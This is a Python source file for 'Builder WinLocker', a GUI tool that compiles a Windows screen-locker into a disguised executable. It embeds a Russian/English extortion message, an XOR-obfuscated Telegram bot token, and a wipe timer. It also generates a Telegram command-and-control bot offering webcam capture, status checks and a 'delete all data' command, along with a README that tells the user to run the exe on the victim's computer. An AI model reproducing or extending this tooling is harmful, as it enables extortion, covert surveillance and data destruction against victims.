import hashlib
import json
import os
import shutil
import subprocess
import sys
import threading
import tkinter as tk
from tkinter import filedialog, messagebox, ttk
import webbrowser

try:
    from PIL import Image, ImageTk
except ImportError:
    pass

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)

LOCKER = os.path.join(HERE, "locker.py")
SRC_DIR = os.path.join(ROOT, "src")
CRASH_DIR = os.path.join(ROOT, "crash-log")
DIST_DIR = os.path.join(ROOT, "dist")

BG = "#121212"
FG = "#e0e0e0"
LABEL_FG = "#cccccc"
INPUT_BG = "#121212"
INPUT_BORDER = "#333333"
BTN_BG = "#444444"

FONT_MAIN = ("Consolas", 10)
FONT_LABEL = ("Consolas", 10)
FONT_BTN = ("Consolas", 12, "bold")

RU_TITLE = "Windows заблокирован"
EN_TITLE = "Windows is locked"

RU_THREAT = (
    "Упс! Вы подверглись хакерской атаке и теперь Ваш компьютер заблокирован, "
    "а все имеющиеся диски и файлы на них зашифрованы хакерской группировкой. "
    "Любые действия, связанные с попыткой наебать систему нанесут непоправимый вред "
    "Вашему компьютеру и приведут к потере всех важных файлов без возможности восстановления.\n"
    "При попытке снять блокировку все ваши данные будут выгружены в сеть и будет подана "
    "рекурсивная нагрузка на ваш процессор, что приведет к его неисправности. "
    "У вас есть 48 часов с момента запуска чтобы ввести код."
)

EN_THREAT = (
    "Oops! You've been hacked and your computer is now locked, and all drives and files "
    "on them have been encrypted by a hacker group. Any actions related to trying to cheat "
    "the system will cause irreparable harm to your computer and lead to the loss of all "
    "important files without the possibility of recovery.\n"
    "If you try to remove the lock, all your data will be uploaded to the network and a "
    "recursive load will be applied to your processor, which will lead to its failure. "
    "You have 48 hours from launch to enter the code."
)

BUILDER_LANG = {
    "ru": {
        "filename": "Название файла",
        "lbl_title": "Заголовок на экране блокировки:",
        "lbl_password": "Пароль для разблокировки:",
        "lbl_delay": "Задержка после попытки (сек):",
        "lbl_wipe": "Таймер удаления (минут, -1 = выкл):",
        "lbl_token": "Telegram Bot Token:",
        "lbl_chat": "Telegram ID:",
        "lbl_locker_lang": "Язык интерфейса блокировщика:",
        "lbl_threat": "Текст сообщения:",
        "lbl_icon": "Иконка для .exe (src/img.png):",
        "lbl_sound": "Звук при запуске (src/sound.mp3):",
        "cb_wallpaper": "Ставить фото на рабочий стол",
        "lbl_wallpaper": "Фото для фона (src/background.png):",
        "btn_build": "СОБРАТЬ .EXE",
        "browse": "выбрать",
        "ft_images": "Изображения",
        "ft_audio": "Аудио",
        "err": "Ошибка",
        "no_locker": "Не найден locker.py в папке code",
        "wall_missing": "Внимание: файл фона не найден. Фон не будет установлен.",
        "installing": "Установка Nuitka, OpenCV, Pillow...",
        "compiling": "Компиляция C++...",
        "crit_err": "Критическая ошибка компилятора...",
        "build_err": "Ошибка сборки. Читай crash-log/build_error.log",
        "done_status": "Готово! Язык: {lang} | Файл: {out}",
        "done_title": "Готово",
        "done_msg": "EXE собран: {out}\nЯзык интерфейса: {lang}\n\nБот с инструкцией: {bot_dir}",
        "exe_not_found": "EXE не найден.",
        "error_prefix": "Ошибка: {e}",
        "build_failed": "Сборка не удалась:\n{e}",
        "gen_bot": "Генерация файлов бота...",
    },
    "en": {
        "filename": "File name",
        "lbl_title": "Lock screen title:",
        "lbl_password": "Unlock password:",
        "lbl_delay": "Delay after attempt (sec):",
        "lbl_wipe": "Wipe timer (minutes, -1 = off):",
        "lbl_token": "Telegram Bot Token:",
        "lbl_chat": "Telegram ID:",
        "lbl_locker_lang": "Locker UI language:",
        "lbl_threat": "Threat message text:",
        "lbl_icon": "Icon for .exe (src/img.png):",
        "lbl_sound": "Startup sound (src/sound.mp3):",
        "cb_wallpaper": "Set wallpaper on desktop",
        "lbl_wallpaper": "Wallpaper image (src/background.png):",
        "btn_build": "BUILD .EXE",
        "browse": "browse",
        "ft_images": "Images",
        "ft_audio": "Audio",
        "err": "Error",
        "no_locker": "locker.py not found in code folder",
        "wall_missing": "Warning: wallpaper file not found. Wallpaper won't be applied.",
        "installing": "Installing Nuitka, OpenCV, Pillow...",
        "compiling": "Compiling C++...",
        "crit_err": "Critical compiler error...",
        "build_err": "Build error. See crash-log/build_error.log",
        "done_status": "Done! Locker lang: {lang} | File: {out}",
        "done_title": "Done",
        "done_msg": "EXE built: {out}\nLocker UI language: {lang}\n\nBot with instructions: {bot_dir}",
        "exe_not_found": "EXE not found.",
        "error_prefix": "Error: {e}",
        "build_failed": "Build failed:\n{e}",
        "gen_bot": "Generating bot files...",
    },
}

def sha256(text):
    return hashlib.sha256(text.encode("utf-8")).hexdigest()

def safe_name(name):
    keep = "-_() "
    cleaned = "".join(c for c in name if c.isalnum() or c in keep).strip()
    return cleaned or "WindowsSecurity"

def encrypt(s, k=42):
    return "".join(chr(ord(c) ^ k) for c in s)

class BuilderApp:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("Builder WinLocker by Skylone_")
        self.root.geometry("1050x800")
        self.root.configure(bg=BG)
        self.root.resizable(False, False)

        os.makedirs(SRC_DIR, exist_ok=True)
        os.makedirs(CRASH_DIR, exist_ok=True)
        os.makedirs(DIST_DIR, exist_ok=True)

        try:
            icon_path = os.path.join(SRC_DIR, "img.png")
            if os.path.exists(icon_path):
                self.icon_img = tk.PhotoImage(file=icon_path)
                self.root.iconphoto(True, self.icon_img)
        except Exception:
            pass

        self.app_name = tk.StringVar(value="WindowsSecurity")
        self.title_text = tk.StringVar(value=EN_TITLE)
        self.password = tk.StringVar(value="1337")
        self.attempt_delay = tk.StringVar(value="60")
        self.wipe_timer = tk.StringVar(value="60")

        self.tg_token = tk.StringVar(value="0000000000000000000000000000000000000000000000")
        self.tg_chat = tk.StringVar(value="0000000000")

        self.logo_path = tk.StringVar(value="src/img.png")
        self.sound_path = tk.StringVar(value="src/sound.mp3")

        self.use_wallpaper = tk.BooleanVar(value=False)
        self.wallpaper_path = tk.StringVar(value="src/background.png")

        self.language = tk.StringVar(value="en")
        self.builder_lang = tk.StringVar(value="en")

        self.building = False
        self.progress_val = 0

        self._labels = {}
        self._buttons = []

        self._build_ui()
        self._center_window()

    def _tr(self, key):
        L = BUILDER_LANG.get(self.builder_lang.get(), BUILDER_LANG["en"])
        return L.get(key, key)

    def _center_window(self):
        self.root.update_idletasks()
        w = self.root.winfo_width()
        h = self.root.winfo_height()
        x = (self.root.winfo_screenwidth() // 2) - (w // 2)
        y = (self.root.winfo_screenheight() // 2) - (h // 2)
        self.root.geometry(f"{w}x{h}+{x}+{y}")

    def _bind_keys(self, widget):
        def paste(event):
            try: widget.event_generate("<<Paste>>")
            except tk.TclError: pass
            return "break"
        def copy(event):
            widget.event_generate("<<Copy>>")
            return "break"
        def select_all(event):
            widget.event_generate("<<SelectAll>>")
            return "break"

        widget.bind("<Control-v>", paste); widget.bind("<Control-V>", paste); widget.bind("<Control-м>", paste); widget.bind("<Control-М>", paste)
        widget.bind("<Control-c>", copy); widget.bind("<Control-C>", copy); widget.bind("<Control-с>", copy); widget.bind("<Control-С>", copy)
        widget.bind("<Control-a>", select_all); widget.bind("<Control-A>", select_all); widget.bind("<Control-ф>", select_all); widget.bind("<Control-Ф>", select_all)

    def _create_entry(self, x, y, label_key, var, width=400):
        lbl = tk.Label(self.canvas, text=self._tr(label_key), bg=BG, fg=LABEL_FG, font=FONT_LABEL)
        lbl.place(x=x, y=y)
        self._labels[label_key] = lbl
        entry = tk.Entry(self.canvas, textvariable=var, bg=INPUT_BG, fg="#888", font=FONT_MAIN,
                         relief="flat", highlightthickness=1, highlightbackground=INPUT_BORDER,
                         highlightcolor="#666", insertbackground="white")
        entry.place(x=x, y=y+22, width=width, height=28)
        self._bind_keys(entry)
        return entry

    def _create_file_entry(self, x, y, label_key, var, ft_key, pattern, width=450):
        lbl = tk.Label(self.canvas, text=self._tr(label_key), bg=BG, fg=LABEL_FG, font=FONT_LABEL)
        lbl.place(x=x, y=y)
        self._labels[label_key] = lbl
        entry = tk.Entry(self.canvas, textvariable=var, bg=INPUT_BG, fg="#888", font=FONT_MAIN,
                         relief="flat", highlightthickness=1, highlightbackground=INPUT_BORDER,
                         highlightcolor="#666", insertbackground="white")
        entry.place(x=x, y=y+22, width=width-85, height=28)
        self._bind_keys(entry)

        def pick():
            path = filedialog.askopenfilename(filetypes=[(self._tr(ft_key), pattern)])
            if path:
                var.set(path)

        btn = tk.Button(self.canvas, text=self._tr("browse"), command=pick, bg=BTN_BG, fg="white", relief="flat",
                        font=FONT_LABEL, cursor="hand2", highlightthickness=1, highlightbackground="#555")
        btn.place(x=x+width-75, y=y+22, width=75, height=28)
        self._buttons.append(btn)

    def _build_ui(self):
        self.canvas = tk.Canvas(self.root, bg=BG, highlightthickness=0)
        self.canvas.pack(fill="both", expand=True)

        try:
            img_path = os.path.join(SRC_DIR, "img.png")
            if os.path.exists(img_path):
                original = Image.open(img_path).convert("RGBA")
                new_size = (int(original.width * 0.6), int(original.height * 0.6))
                original = original.resize(new_size, Image.Resampling.LANCZOS)
                bg_img = Image.new("RGBA", original.size, (18, 18, 18, 255))
                blended = Image.blend(bg_img, original, 0.05)
                self.bg_photo = ImageTk.PhotoImage(blended)
                self.canvas.create_image(525, 375, image=self.bg_photo, anchor="center", tags="bg_img")
        except Exception:
            pass

        x1 = 50
        self._create_entry(x1, 40, "filename", self.app_name)
        self._create_entry(x1, 110, "lbl_title", self.title_text)
        self._create_entry(x1, 180, "lbl_password", self.password)
        self._create_entry(x1, 250, "lbl_delay", self.attempt_delay)
        self._create_entry(x1, 320, "lbl_wipe", self.wipe_timer)
        self._create_entry(x1, 390, "lbl_token", self.tg_token)
        self._create_entry(x1, 460, "lbl_chat", self.tg_chat)

        self.lbl_locker_lang = tk.Label(self.canvas, text=self._tr("lbl_locker_lang"), bg=BG, fg=LABEL_FG, font=FONT_LABEL)
        self.lbl_locker_lang.place(x=x1, y=525)
        self._labels["lbl_locker_lang"] = self.lbl_locker_lang

        tk.Radiobutton(
            self.canvas, text="Русский", variable=self.language, value="ru",
            bg=BG, fg=LABEL_FG, selectcolor=INPUT_BG, activebackground=BG,
            activeforeground="#fff", font=FONT_LABEL, cursor="hand2",
            command=self._on_lang_change
        ).place(x=x1, y=547)
        tk.Radiobutton(
            self.canvas, text="English", variable=self.language, value="en",
            bg=BG, fg=LABEL_FG, selectcolor=INPUT_BG, activebackground=BG,
            activeforeground="#fff", font=FONT_LABEL, cursor="hand2",
            command=self._on_lang_change
        ).place(x=x1 + 120, y=547)

        x2 = 550
        lbl_threat = tk.Label(self.canvas, text=self._tr("lbl_threat"), bg=BG, fg=LABEL_FG, font=FONT_LABEL)
        lbl_threat.place(x=x2, y=40)
        self._labels["lbl_threat"] = lbl_threat

        self.threat_text_widget = tk.Text(self.canvas, bg=INPUT_BG, fg="#888", font=FONT_MAIN,
                                          relief="flat", highlightthickness=1, highlightbackground=INPUT_BORDER,
                                          highlightcolor="#666", insertbackground="white", wrap="word")
        self.threat_text_widget.place(x=x2, y=62, width=450, height=230)
        self._bind_keys(self.threat_text_widget)
        self.threat_text_widget.insert("1.0", EN_THREAT)

        self._create_file_entry(x2, 320, "lbl_icon", self.logo_path, "ft_images", "*.png *.jpg *.jpeg *.ico")
        self._create_file_entry(x2, 380, "lbl_sound", self.sound_path, "ft_audio", "*.mp3 *.wav")

        self.cb_wallpaper = tk.Checkbutton(
            self.canvas, text=self._tr("cb_wallpaper"), variable=self.use_wallpaper,
            bg=BG, fg=LABEL_FG, selectcolor=INPUT_BG, activebackground=BG, activeforeground="#fff",
            font=FONT_LABEL, cursor="hand2"
        )
        self.cb_wallpaper.place(x=x2, y=440)
        self._labels["cb_wallpaper"] = self.cb_wallpaper

        self._create_file_entry(x2, 465, "lbl_wallpaper", self.wallpaper_path, "ft_images", "*.png *.jpg *.jpeg *.bmp")

        self.build_btn = tk.Button(self.canvas, text=self._tr("btn_build"), command=self._build_clicked,
                                   bg=BTN_BG, fg="#fff", activebackground="#555555",
                                   activeforeground="white", relief="flat", cursor="hand2",
                                   font=FONT_BTN, padx=60, pady=12)
        self.build_btn.place(relx=0.5, y=610, anchor="center")
        self._labels["btn_build"] = self.build_btn

        self.progress = ttk.Progressbar(self.canvas, orient="horizontal", length=400, mode="determinate")
        self.progress.place(relx=0.5, y=660, anchor="center")

        self.progress_lbl = tk.Label(self.canvas, text="0% / 100%", bg=BG, fg="#9ca3af", font=FONT_MAIN)
        self.progress_lbl.place(relx=0.5, y=680, anchor="center")

        tk.Label(self.canvas, text="V3.0", bg=BG, fg="#666", font=FONT_MAIN).place(x=50, y=715)

        github_lbl = tk.Label(self.canvas, text="GitHub", bg=BG, fg="#666", font=FONT_MAIN, cursor="hand2")
        github_lbl.place(x=50, y=745)
        github_lbl.bind("<Button-1>", lambda e: webbrowser.open_new_tab("https://github.com/skylone7/winlocker"))
        github_lbl.bind("<Enter>", lambda e: github_lbl.config(fg="#ffffff"))
        github_lbl.bind("<Leave>", lambda e: github_lbl.config(fg="#666666"))

        self.status = tk.Label(self.canvas, text="", fg="#9ca3af", bg=BG, font=("Segoe UI", 9))
        self.status.place(relx=0.5, y=710, anchor="center")

        rb_ru = tk.Radiobutton(self.canvas, text="RU", variable=self.builder_lang, value="ru",
                               command=self._apply_builder_lang, bg=BG, fg=LABEL_FG, selectcolor=INPUT_BG,
                               activebackground=BG, activeforeground="#fff", font=FONT_LABEL, cursor="hand2")
        rb_ru.place(x=950, y=745, anchor="e")
        rb_en = tk.Radiobutton(self.canvas, text="EN", variable=self.builder_lang, value="en",
                               command=self._apply_builder_lang, bg=BG, fg=LABEL_FG, selectcolor=INPUT_BG,
                               activebackground=BG, activeforeground="#fff", font=FONT_LABEL, cursor="hand2")
        rb_en.place(x=1000, y=745, anchor="e")

    def _apply_builder_lang(self):
        for key, lbl in self._labels.items():
            lbl.config(text=self._tr(key))
        for btn in self._buttons:
            btn.config(text=self._tr("browse"))

    def _on_lang_change(self):
        is_en = self.language.get() == "en"
        cur_title = self.title_text.get().strip()
        cur_text = self.threat_text_widget.get("1.0", tk.END).strip()

        if cur_title in (RU_TITLE, EN_TITLE, ""):
            self.title_text.set(EN_TITLE if is_en else RU_TITLE)
        if cur_text in (RU_THREAT, EN_THREAT, ""):
            self.threat_text_widget.delete("1.0", tk.END)
            self.threat_text_widget.insert("1.0", EN_THREAT if is_en else RU_THREAT)

    def _set_status(self, text, color="#9ca3af"):
        self.status.config(text=text, fg=color)
        self.root.update_idletasks()

    def _update_progress(self):
        if not self.building:
            return
        if self.progress_val < 95:
            self.progress_val += 1
            self.progress["value"] = self.progress_val
            self.progress_lbl.config(text=f"{self.progress_val}% / 100%")
        self.root.after(1000, self._update_progress)

    def _build_clicked(self):
        if not os.path.exists(LOCKER):
            messagebox.showerror(self._tr("err"), self._tr("no_locker"))
            return
        self.build_btn.config(state="disabled")
        self.building = True
        self.progress_val = 0
        self.progress["value"] = 0
        self.progress_lbl.config(text="0% / 100%")
        self.root.after(100, self._update_progress)
        threading.Thread(target=self._build, daemon=True).start()

    def _build(self):
        log_path = os.path.join(CRASH_DIR, "build_error.log")
        if os.path.exists(log_path): os.remove(log_path)

        try:
            name = safe_name(self.app_name.get())

            logo_src = self.logo_path.get().strip()
            if not os.path.isabs(logo_src): logo_src = os.path.join(ROOT, logo_src)

            sound_src = self.sound_path.get().strip()
            if not os.path.isabs(sound_src): sound_src = os.path.join(ROOT, sound_src)

            wall_src = self.wallpaper_path.get().strip()
            if not os.path.isabs(wall_src): wall_src = os.path.join(ROOT, wall_src)

            work = os.path.join(CRASH_DIR, "_build")
            if os.path.exists(work):
                shutil.rmtree(work)
            os.makedirs(work, exist_ok=True)
            src_work = os.path.join(work, "src")
            os.makedirs(src_work, exist_ok=True)

            chat_val = self.tg_chat.get().strip()
            token_val = self.tg_token.get().strip()

            try:
                wipe_mins = int(self.wipe_timer.get())
            except ValueError:
                wipe_mins = 60

            lang_code = "en" if self.language.get() == "en" else "ru"

            enc_token = encrypt(token_val)
            enc_chat = encrypt(chat_val)

            with open(LOCKER, "r", encoding="utf-8") as f:
                locker_src = f.read()

            locker_src = locker_src.replace('_ENC_TOKEN = ""', f'_ENC_TOKEN = "{enc_token}"')
            locker_src = locker_src.replace('_ENC_CHAT = ""', f'_ENC_CHAT = "{enc_chat}"')

            with open(os.path.join(work, "locker.py"), "w", encoding="utf-8") as f:
                f.write(locker_src)

            snd_name = ""
            add_data = []

            if os.path.exists(sound_src):
                snd_name = os.path.basename(sound_src)
                shutil.copy2(sound_src, os.path.join(work, snd_name))
                add_data.append(f"--include-data-file={snd_name}={snd_name}")

            wall_enabled = self.use_wallpaper.get()
            wall_file = ""

            if wall_enabled:
                if os.path.exists(wall_src):
                    wall_ext = os.path.splitext(wall_src)[1]
                    wall_file = f"src/background{wall_ext}"
                    shutil.copy2(wall_src, os.path.join(work, wall_file))
                    add_data.append(f"--include-data-file={wall_file}={wall_file}")
                else:
                    self._set_status(self._tr("wall_missing"), "#f87171")
                    wall_enabled = False

            cfg = {
                "title": self.title_text.get() or (EN_TITLE if lang_code == "en" else RU_TITLE),
                "password_hash": sha256(self.password.get()),
                "attempt_delay_seconds": int(float(self.attempt_delay.get() or 60)),
                "wipe_timer_minutes": wipe_mins,
                "threat_text": self.threat_text_widget.get("1.0", tk.END).strip(),
                "sound_file": snd_name,
                "wallpaper_enabled": wall_enabled,
                "wallpaper_file": wall_file,
                "language": lang_code,
            }
            cfg_path = os.path.join(work, "lock_config.json")
            with open(cfg_path, "w", encoding="utf-8") as f:
                json.dump(cfg, f, ensure_ascii=False, indent=2)
            add_data.append("--include-data-file=lock_config.json=lock_config.json")

            img_src = os.path.join(SRC_DIR, "img.png")
            if os.path.exists(img_src):
                shutil.copy2(img_src, os.path.join(src_work, "img.png"))
                add_data.append("--include-data-file=src/img.png=src/img.png")

            self._set_status(self._tr("gen_bot"))
            bot_dir = os.path.join(DIST_DIR, f"{name}_bot")
            os.makedirs(bot_dir, exist_ok=True)

            bot_code = f'''import sys
import telebot

BOT_TOKEN = "{token_val}"
MY_CHAT_ID = str({chat_val})

bot = telebot.TeleBot(BOT_TOKEN)

@bot.message_handler(commands=['start', 'help'])
def send_welcome(message):
    if str(message.chat.id) != MY_CHAT_ID:
        return
    bot.reply_to(
        message,
        "Locker Bot\\n\\n"
        "/photo - сделать фото\\n"
        "/status - статус ПК\\n"
        "/del_locker - удалить винлокер и следы\\n"
        "/del_permanently - УДАЛИТЬ ВСЕ ДАННЫЕ И ПЕРЕЗАГРУЗИТЬ\\n"
        "/help - эта справка",
        parse_mode="Markdown"
    )

@bot.message_handler(commands=['photo'])
def cmd_photo(message):
    if str(message.chat.id) != MY_CHAT_ID: return
    bot.reply_to(message, "Отправляю запрос на фото (доступно только когда .exe запущен)")

@bot.message_handler(commands=['status'])
def cmd_status(message):
    if str(message.chat.id) != MY_CHAT_ID: return
    bot.reply_to(message, "Запрос статуса отправлен (доступно только когда .exe запущен)")

@bot.message_handler(commands=['del_locker'])
def cmd_del(message):
    if str(message.chat.id) != MY_CHAT_ID: return
    bot.reply_to(message, "Команда на удаление винлокера отправлена (доступно только когда .exe запущен)")

@bot.message_handler(commands=['del_permanently'])
def cmd_del_perm(message):
    if str(message.chat.id) != MY_CHAT_ID: return
    bot.reply_to(message, "Команда на полное удаление отправлена (доступно только когда .exe запущен)")

def main():
    print("=" * 60)
    print("  Бот запущен и слушает команды")
    print("=" * 60)
    print()

    try:
        me = bot.get_me()
        print(f"[OK] Токен верный: @{{me.username}} (id={{me.id}})")
    except Exception as e:
        print(f"[ERR] Ошибка токена: {{e}}")
        input("\\nEnter для выхода...")
        return

    try:
        bot.delete_webhook(drop_pending_updates=True)
        print("[OK] Очередь обновлений очищена")
    except Exception:
        pass

    print("\\nОжидание команд... (Напиши /help в Telegram)")
    print("Для выхода нажми Ctrl+C\\n")
    bot.infinity_polling()

if __name__ == '__main__':
    main()
'''
            with open(os.path.join(bot_dir, "bot.py"), "w", encoding="utf-8") as f:
                f.write(bot_code)

            bot_bat = '''@echo off
chcp 65001 >nul
title Bot Setup Verifier
echo ============================================================
echo  Проверка настройки Telegram-бота
echo ============================================================
echo.
echo [1/2] Установка библиотеки pyTelegramBotAPI...
py -m pip install pyTelegramBotAPI
echo.
echo [2/2] Запуск бота...
py bot.py
pause
'''
            with open(os.path.join(bot_dir, "start_bot.bat"), "w", encoding="utf-8") as f:
                f.write(bot_bat)

            readme = f"""=== {name} — инструкция ===

[ ПОРЯДОК ЗАПУСКА ]

ШАГ 1.  Запусти  start_bot.bat
ШАГ 2.  Запусти  {name}.exe  на компьютере жертвы

[ КОМАНДЫ В БОТЕ ]

/photo   — свежее фото с камеры жертвы
/status  — текущий статус ПК и время работы
/del_locker — остановить блокировку и удалить все следы
/del_permanently — ПОЛНОЕ УДАЛЕНИЕ ВСЕХ ДАННЫХ (ОПАСНО)
/help    — показать список команд

Файл для запуска: {name}.exe
"""
            with open(os.path.join(bot_dir, "README.txt"), "w", encoding="utf-8") as f:
                f.write(readme)

            icon_arg = []
            if logo_src and os.path.exists(logo_src) and logo_src.lower() not in ("none", "-1"):
                ico_path = self._make_icon(logo_src, work)
                if ico_path: icon_arg = [f"--windows-icon-from-ico={ico_path}"]

            self._set_status(self._tr("installing"))
            subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade", "nuitka", "zstandard", "ordered-set", "opencv-python-headless", "pillow"], check=True)

            self._set_status(self._tr("compiling"))

            cmd = [
                sys.executable, "-m", "nuitka",
                "--onefile",
                "--onefile-no-compression",
                "--windows-console-mode=disable",
                "--enable-plugin=tk-inter",
                "--assume-yes-for-downloads",
                f"--output-dir={DIST_DIR}",
                f"--output-filename={name}.exe",
                "--remove-output",
                "--include-package=cv2",
                "--include-package=PIL"
            ]

            cmd += add_data
            cmd += icon_arg
            cmd.append("locker.py")

            with open(log_path, "w", encoding="utf-8") as log_file:
                process = subprocess.Popen(cmd, cwd=work, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, creationflags=0x08000000)
                for line in process.stdout:
                    log_file.write(line)
                    if "FATAL" in line:
                        self._set_status(self._tr("crit_err"), "#f87171")
                process.wait()

            if process.returncode != 0:
                raise Exception(self._tr("build_err"))

            out = os.path.join(DIST_DIR, name + ".exe")
            if os.path.exists(out):
                self.progress_val = 100
                self.progress["value"] = 100
                self.progress_lbl.config(text="100% / 100%")
                self._set_status(self._tr("done_status").format(lang=lang_code.upper(), out=out), "#34d399")
                messagebox.showinfo(self._tr("done_title"), self._tr("done_msg").format(out=out, lang=lang_code.upper(), bot_dir=bot_dir))
            else:
                raise Exception(self._tr("exe_not_found"))

        except Exception as e:
            self._set_status(self._tr("error_prefix").format(e=e), "#f87171")
            messagebox.showerror(self._tr("err"), self._tr("build_failed").format(e=e))
        finally:
            self.building = False
            self.build_btn.config(state="normal")

    def _make_icon(self, src, work):
        try:
            from PIL import Image
            img = Image.open(src).convert("RGBA")
            ico_path = os.path.join(work, "app.ico")
            img.save(ico_path, format="ICO", sizes=[(16, 16), (32, 32), (48, 48), (64, 64), (128, 128), (256, 256)])
            return ico_path
        except:
            return None

    def run(self):
        self.root.mainloop()

if __name__ == "__main__":
    BuilderApp().run()